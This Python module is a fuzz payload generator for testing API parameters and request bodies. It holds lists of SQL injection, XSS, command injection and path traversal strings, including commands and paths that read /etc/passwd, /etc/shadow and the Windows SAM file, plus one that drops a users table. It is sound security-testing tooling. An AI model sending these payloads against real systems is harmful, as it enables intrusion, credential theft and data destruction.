import random
import string
from typing import Dict, List, Any, Optional
from dataclasses import dataclass, field


@dataclass
class FuzzPayload:
    value: Any
    payload_type: str
    description: str
    category: str


SQL_INJECTION_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "'; DROP TABLE users; --",
    "' UNION SELECT NULL, NULL, NULL --",
    "' UNION SELECT username, password FROM users --",
    "admin' --",
    "admin' #",
    "1' OR '1'='1",
    "1' AND '1'='2",
    "'; EXEC sp_executesql N'SELECT @@version'; --",
    "' WAITFOR DELAY '0:0:5' --",
    "1; SELECT * FROM information_schema.tables --",
    "' OR 1=1 LIMIT 1 --",
    "1' AND SLEEP(5) --",
    "' UNION ALL SELECT NULL, NULL, NULL--",
    "' AND (SELECT COUNT(*) FROM users) > 0 --",
    "') OR ('1'='1",
    "'; DECLARE @v VARCHAR(8000); SELECT @v = 0x00 --",
    "' OR pg_sleep(5) --",
    "1' AND BENCHMARK(1000000,MD5('A')) --",
]

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "<body onload=alert('XSS')>",
    "<iframe src=javascript:alert('XSS')>",
    "<input onfocus=alert('XSS') autofocus>",
    "<details open ontoggle=alert('XSS')>",
    "<marquee onstart=alert('XSS')>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",
    "<keygen onfocus=alert('XSS') autofocus>",
    "<object data=javascript:alert('XSS')>",
    "<embed src=javascript:alert('XSS')>",
    "<applet code=javascript:alert('XSS')>",
    "javascript:alert('XSS')",
    "vbscript:alert('XSS')",
    "<a href=\"javascript:alert('XSS')\">click</a>",
    "<form action=\"javascript:alert('XSS')\"><input type=submit></form>",
    "<svg><script>alert('XSS')</script></svg>",
    "<math><mtext><table><mglyph><style><![CDATA[</style><img title=\"]]></style><img src=x onerror=alert('XSS')>\">",
    "'';!--\"<XSS>=&{()}",
    "<img src=\"x\" onerror=\"alert('XSS')\">",
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "<<script>alert('XSS');//<</script>",
    "<sc\\\\x00ript>alert('XSS')</sc\\\\x00ript>",
]

COMMAND_INJECTION_PAYLOADS = [
    "; ls -la",
    "| ls -la",
    "`ls -la`",
    "$(ls -la)",
    "&& whoami",
    "|| whoami",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "`cat /etc/passwd`",
    "$(cat /etc/passwd)",
    "; ping -c 5 127.0.0.1",
    "& dir",
    "| dir",
    "; dir",
    "&& dir",
    "|| dir",
    "`id`",
    "$(id)",
    "; uname -a",
    "| uname -a",
    "; cat /etc/shadow",
    "`cat /etc/shadow`",
    "; net user",
    "& net user",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "..\\..\\..\\..\\windows\\system32\\config\\sam",
    "../../../../etc/shadow",
    "....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "....//....//etc/passwd",
    "..;/..;/..;/..;/etc/passwd",
    "\\..\\..\\..\\windows\\system32\\cmd.exe",
    "..%5c..%5c..%5cwindows%5csystem32%5ccmd.exe",
    "/etc/passwd",
    "C:\\windows\\system32\\cmd.exe",
    "C:/windows/system32/cmd.exe",
    "file:///etc/passwd",
    "file:///C:/windows/system32/cmd.exe",
]

FORMAT_STRING_PAYLOADS = [
    "%s%s%s%s%s%s%s%s",
    "%x%x%x%x%x%x%x%x",
    "%n%n%n%n%n%n%n%n",
    "%d%d%d%d%d%d%d%d",
    "%p%p%p%p%p%p%p%p",
    "%08x.%08x.%08x.%08x",
    "%s" * 100,
    "%x" * 100,
]

BUFFER_OVERFLOW_PAYLOADS = [
    "A" * 256,
    "A" * 512,
    "A" * 1024,
    "A" * 2048,
    "A" * 4096,
    "A" * 8192,
    "\x00" * 100,
    "\xFF" * 100,
    "A" * 10000,
    "B" * 50000,
]

NULL_BYTE_PAYLOADS = [
    "%00",
    "\x00",
    "test\x00.jpg",
    "test%00.jpg",
    "test\x00",
    "test%00",
]

SPECIAL_CHARACTERS = [
    '!', '@', '#', '$', '%', '^', '&', '*', '(', ')', '-', '_', '=', '+',
    '[', ']', '{', '}', '\\', '|', ';', ':', "'", '"', ',', '.', '/', '<', '>', '?',
    '`', '~', ' ', '\t', '\n', '\r', '\x00',
    "!@#$%^&*()",
    "<>&\"'/",
    "'\";\\",
]

BOUNDARY_VALUES = {
    'integer': [
        0, 1, -1, 9999999999, -9999999999,
        2147483647, -2147483648,
        2147483648, -2147483649,
        9223372036854775807, -9223372036854775808,
    ],
    'float': [
        0.0, 0.01, -0.01,
        9999999999.99999, -9999999999.99999,
        float('inf'), float('-inf'), float('nan'),
        0.0000000001, -0.0000000001,
    ],
    'string': [
        '', ' ', '\t', '\n',
        'a', 'A', '1',
        'a' * 255, 'a' * 256,
        '0', 'true', 'false', 'null', 'undefined', 'None',
        'あ', '😊', '🎮',
    ],
    'boolean': [
        True, False,
        'true', 'false', 'True', 'False', 'TRUE', 'FALSE',
        '1', '0', 'yes', 'no',
    ]
}

TYPE_CONFUSION_PAYLOADS = [
    None, True, False,
    0, 1, -1,
    0.0, 1.0,
    [], {},
    '', 'null', 'undefined',
    ['array'], {'key': 'value'},
    ['a', 'b', 'c'], {'nested': {'key': 'value'}},
]

EMPTY_VALUES = [
    '', None,
    [], {},
    ' ', '\t', '\n',
    'null', 'undefined', 'None',
]


class FuzzPayloadGenerator:
    def __init__(self):
        self.categories = {
            'sql_injection': SQL_INJECTION_PAYLOADS,
            'xss': XSS_PAYLOADS,
            'command_injection': COMMAND_INJECTION_PAYLOADS,
            'path_traversal': PATH_TRAVERSAL_PAYLOADS,
            'format_string': FORMAT_STRING_PAYLOADS,
            'buffer_overflow': BUFFER_OVERFLOW_PAYLOADS,
            'null_byte': NULL_BYTE_PAYLOADS,
            'special_chars': SPECIAL_CHARACTERS,
            'empty_values': EMPTY_VALUES,
            'type_confusion': TYPE_CONFUSION_PAYLOADS,
        }

    def generate_payloads_for_parameter(
        self,
        param_type: str = 'string',
        param_format: Optional[str] = None,
        max_length: Optional[int] = None,
        required: bool = False,
        include_boundary: bool = True,
        include_injection: bool = True,
        include_special: bool = True,
    ) -> List[FuzzPayload]:
        payloads = []

        if include_boundary:
            payloads.extend(self._generate_boundary_values(param_type, param_format, max_length))

        if include_injection:
            payloads.extend(self._generate_injection_payloads(param_type))

        if include_special:
            payloads.extend(self._generate_special_payloads(param_type))

        if not required:
            payloads.extend(self._generate_empty_payloads())

        payloads.extend(self._generate_type_confusion_payloads())

        return payloads

    def _generate_boundary_values(
        self,
        param_type: str,
        param_format: Optional[str] = None,
        max_length: Optional[int] = None
    ) -> List[FuzzPayload]:
        payloads = []
        type_key = param_type if param_type in BOUNDARY_VALUES else 'string'

        for value in BOUNDARY_VALUES[type_key]:
            payloads.append(FuzzPayload(
                value=value,
                payload_type='boundary',
                description=f'Boundary value for {type_key}',
                category='boundary'
            ))

        if max_length:
            payloads.append(FuzzPayload(
                value='a' * max_length,
                payload_type='boundary_max',
                description=f'String at max length ({max_length})',
                category='boundary'
            ))
            payloads.append(FuzzPayload(
                value='a' * (max_length + 1),
                payload_type='boundary_overflow',
                description=f'String exceeding max length ({max_length + 1})',
                category='boundary'
            ))

        if param_format == 'int32':
            payloads.extend([
                FuzzPayload(value=2147483647, payload_type='boundary', description='Int32 max', category='boundary'),
                FuzzPayload(value=-2147483648, payload_type='boundary', description='Int32 min', category='boundary'),
            ])
        elif param_format == 'int64':
            payloads.extend([
                FuzzPayload(value=9223372036854775807, payload_type='boundary', description='Int64 max', category='boundary'),
                FuzzPayload(value=-9223372036854775808, payload_type='boundary', description='Int64 min', category='boundary'),
            ])
        elif param_format == 'float' or param_format == 'double':
            payloads.extend([
                FuzzPayload(value=float('inf'), payload_type='boundary', description='Infinity', category='boundary'),
                FuzzPayload(value=float('-inf'), payload_type='boundary', description='Negative infinity', category='boundary'),
                FuzzPayload(value=float('nan'), payload_type='boundary', description='NaN', category='boundary'),
            ])
        elif param_format == 'date':
            payloads.extend([
                FuzzPayload(value='0000-00-00', payload_type='boundary', description='Invalid date', category='boundary'),
                FuzzPayload(value='9999-12-31', payload_type='boundary', description='Max date', category='boundary'),
                FuzzPayload(value='2023-02-29', payload_type='boundary', description='Invalid leap year date', category='boundary'),
            ])
        elif param_format == 'date-time':
            payloads.extend([
                FuzzPayload(value='0000-00-00T00:00:00Z', payload_type='boundary', description='Invalid datetime', category='boundary'),
                FuzzPayload(value='9999-12-31T23:59:59Z', payload_type='boundary', description='Max datetime', category='boundary'),
            ])
        elif param_format == 'email':
            payloads.extend([
                FuzzPayload(value='test@test.com', payload_type='boundary', description='Valid email', category='boundary'),
                FuzzPayload(value='invalid-email', payload_type='boundary', description='Invalid email format', category='boundary'),
                FuzzPayload(value='a@b.c', payload_type='boundary', description='Minimal email', category='boundary'),
            ])
        elif param_format == 'uri' or param_format == 'url':
            payloads.extend([
                FuzzPayload(value='http://example.com', payload_type='boundary', description='Valid URL', category='boundary'),
                FuzzPayload(value='javascript:alert(1)', payload_type='boundary', description='JavaScript URL', category='boundary'),
                FuzzPayload(value='file:///etc/passwd', payload_type='boundary', description='File URL', category='boundary'),
            ])
        elif param_format == 'uuid':
            payloads.extend([
                FuzzPayload(value='00000000-0000-0000-0000-000000000000', payload_type='boundary', description='Nil UUID', category='boundary'),
                FuzzPayload(value='invalid-uuid', payload_type='boundary', description='Invalid UUID', category='boundary'),
            ])
        elif param_format == 'ipv4':
            payloads.extend([
                FuzzPayload(value='0.0.0.0', payload_type='boundary', description='Zero IP', category='boundary'),
                FuzzPayload(value='255.255.255.255', payload_type='boundary', description='Max IP', category='boundary'),
                FuzzPayload(value='999.999.999.999', payload_type='boundary', description='Invalid IP', category='boundary'),
            ])
        elif param_format == 'ipv6':
            payloads.extend([
                FuzzPayload(value='::1', payload_type='boundary', description='Loopback IPv6', category='boundary'),
                FuzzPayload(value='::', payload_type='boundary', description='Unspecified IPv6', category='boundary'),
                FuzzPayload(value='invalid', payload_type='boundary', description='Invalid IPv6', category='boundary'),
            ])

        return payloads

    def _generate_injection_payloads(self, param_type: str) -> List[FuzzPayload]:
        payloads = []

        for category, values in self.categories.items():
            if category in ('empty_values', 'type_confusion'):
                continue
            for value in values:
                payloads.append(FuzzPayload(
                    value=value,
                    payload_type=category,
                    description=f'{category} payload',
                    category=category
                ))

        return payloads

    def _generate_special_payloads(self, param_type: str) -> List[FuzzPayload]:
        payloads = []

        payloads.append(FuzzPayload(
            value=random.choice(string.ascii_letters) * 10000,
            payload_type='long_string',
            description='Very long string (10000 chars)',
            category='special'
        ))

        payloads.append(FuzzPayload(
            value=''.join(random.choices(string.printable, k=1000)),
            payload_type='random_chars',
            description='Random printable characters',
            category='special'
        ))

        payloads.append(FuzzPayload(
            value='<>' * 5000,
            payload_type='repeated_tags',
            description='Repeated angle brackets',
            category='special'
        ))

        payloads.append(FuzzPayload(
            value='a' * 100000,
            payload_type='extremely_long',
            description='Extremely long string (100K chars)',
            category='special'
        ))

        payloads.append(FuzzPayload(
            value='1e9999',
            payload_type='scientific_notation',
            description='Large number in scientific notation',
            category='special'
        ))

        payloads.append(FuzzPayload(
            value='\x00' * 1000,
            payload_type='null_bytes',
            description='Multiple null bytes',
            category='special'
        ))

        unicode_payloads = [
            '\u202Etest\u202C',
            'normal\u0000injected',
            'test\u0000',
            '\u0000test',
            '\U0001F600' * 1000,
            ''.join(chr(i) for i in range(0, 0x110000, 1000)),
        ]

        for value in unicode_payloads:
            payloads.append(FuzzPayload(
                value=value,
                payload_type='unicode_manipulation',
                description='Unicode manipulation payload',
                category='special'
            ))

        return payloads

    def _generate_empty_payloads(self) -> List[FuzzPayload]:
        return [
            FuzzPayload(
                value=value,
                payload_type='empty',
                description=f'Empty/blank value: {repr(value)}',
                category='empty'
            )
            for value in EMPTY_VALUES
        ]

    def _generate_type_confusion_payloads(self) -> List[FuzzPayload]:
        return [
            FuzzPayload(
                value=value,
                payload_type='type_confusion',
                description=f'Type confusion: {type(value).__name__}',
                category='type_confusion'
            )
            for value in TYPE_CONFUSION_PAYLOADS
        ]

    def generate_request_body_payloads(
        self,
        schema: Dict[str, Any],
        depth: int = 0
    ) -> List[Dict[str, Any]]:
        payloads = []

        if depth > 3:
            return payloads

        if '_oneOf_schemas' in schema:
            for sub_schema in schema['_oneOf_schemas']:
                payloads.extend(self.generate_request_body_payloads(sub_schema, depth + 1))
            return payloads

        if '_anyOf_schemas' in schema:
            for sub_schema in schema['_anyOf_schemas']:
                payloads.extend(self.generate_request_body_payloads(sub_schema, depth + 1))
            return payloads

        schema_type = schema.get('type', 'object')
        properties = schema.get('properties', {})
        required = schema.get('required', [])

        if schema_type == 'array':
            items_schema = schema.get('items', {})
            if items_schema:
                item_payloads = self.generate_request_body_payloads(items_schema, depth + 1)
                if item_payloads:
                    return [[item] for item in item_payloads[:5]] + [item_payloads[:3]]
                return [[self._get_sample_value(items_schema)]]
            return [[]]

        if schema_type == 'object' and not properties:
            additional_properties = schema.get('additionalProperties')
            if additional_properties and isinstance(additional_properties, dict):
                sample_value = self._get_sample_value(additional_properties)
                return [{'dynamic_key': sample_value}]
            return [{}]

        if not properties:
            if schema_type != 'object':
                return [self._get_sample_value(schema)]
            return [{}]

        base_payload = {}
        nested_payloads = {}

        for prop_name, prop_schema in properties.items():
            prop_type = prop_schema.get('type', 'string')
            if prop_type == 'object' and prop_schema.get('properties'):
                nested_vals = self.generate_request_body_payloads(prop_schema, depth + 1)
                nested_payloads[prop_name] = nested_vals
                base_payload[prop_name] = nested_vals[0] if nested_vals else {}
            elif prop_type == 'array':
                items_schema = prop_schema.get('items', {})
                if items_schema.get('type') == 'object' and items_schema.get('properties'):
                    nested_vals = self.generate_request_body_payloads(items_schema, depth + 1)
                    nested_payloads[prop_name] = [[val] for val in nested_vals[:3]]
                    base_payload[prop_name] = [nested_vals[0]] if nested_vals else []
                else:
                    base_payload[prop_name] = self._get_sample_value(prop_schema)
            else:
                base_payload[prop_name] = self._get_sample_value(prop_schema)

        payloads.append(dict(base_payload))

        for prop_name in required:
            if prop_name in base_payload:
                modified = dict(base_payload)
                del modified[prop_name]
                payloads.append(modified)

        for nested_prop, nested_vals in nested_payloads.items():
            for i, nested_val in enumerate(nested_vals[1:5]):
                modified = dict(base_payload)
                modified[nested_prop] = nested_val
                payloads.append(modified)

        for prop_name, prop_schema in properties.items():
            prop_type = prop_schema.get('type', 'string')

            if prop_type == 'object' and prop_schema.get('properties'):
                continue

            if prop_type == 'array' and prop_schema.get('items', {}).get('type') == 'object':
                continue

            param_payloads = self.generate_payloads_for_parameter(
                param_type=prop_type,
                param_format=prop_schema.get('format'),
                max_length=prop_schema.get('maxLength'),
                required=prop_name in required
            )

            for fuzz_payload in param_payloads[:20]:
                modified = dict(base_payload)
                modified[prop_name] = fuzz_payload.value
                payloads.append(modified)

        if not payloads:
            payloads = [dict(base_payload)]

        return payloads

    def _get_sample_value(self, schema: Dict[str, Any], depth: int = 0) -> Any:
        if depth > 5:
            return None

        schema_type = schema.get('type', 'string')
        schema_format = schema.get('format')

        if 'example' in schema:
            return schema['example']
        if 'default' in schema:
            return schema['default']
        if 'enum' in schema and schema['enum']:
            return schema['enum'][0]

        if '_oneOf_schemas' in schema and schema['_oneOf_schemas']:
            return self._get_sample_value(schema['_oneOf_schemas'][0], depth + 1)

        if '_anyOf_schemas' in schema and schema['_anyOf_schemas']:
            return self._get_sample_value(schema['_anyOf_schemas'][0], depth + 1)

        if schema_type == 'integer':
            return 1
        elif schema_type == 'number':
            return 1.0
        elif schema_type == 'boolean':
            return True
        elif schema_type == 'array':
            items_schema = schema.get('items', {})
            if items_schema:
                item_val = self._get_sample_value(items_schema, depth + 1)
                return [item_val] if item_val is not None else []
            return []
        elif schema_type == 'object':
            properties = schema.get('properties', {})
            if properties:
                obj = {}
                for prop_name, prop_schema in properties.items():
                    val = self._get_sample_value(prop_schema, depth + 1)
                    if val is not None:
                        obj[prop_name] = val
                return obj
            additional_properties = schema.get('additionalProperties')
            if additional_properties and isinstance(additional_properties, dict):
                addl_val = self._get_sample_value(additional_properties, depth + 1)
                return {'key': addl_val} if addl_val is not None else {}
            return {}
        elif schema_type == 'string':
            if schema_format == 'date':
                return '2023-01-01'
            elif schema_format == 'date-time':
                return '2023-01-01T00:00:00Z'
            elif schema_format == 'email':
                return 'test@example.com'
            elif schema_format == 'uri':
                return 'http://example.com'
            elif schema_format == 'uuid':
                return '550e8400-e29b-41d4-a716-446655440000'
            elif schema_format == 'password':
                return 'TestPass123!'
            elif schema_format == 'byte':
                return 'dGVzdA=='
            elif schema_format == 'binary':
                return b'test'
            return 'test'
        return None
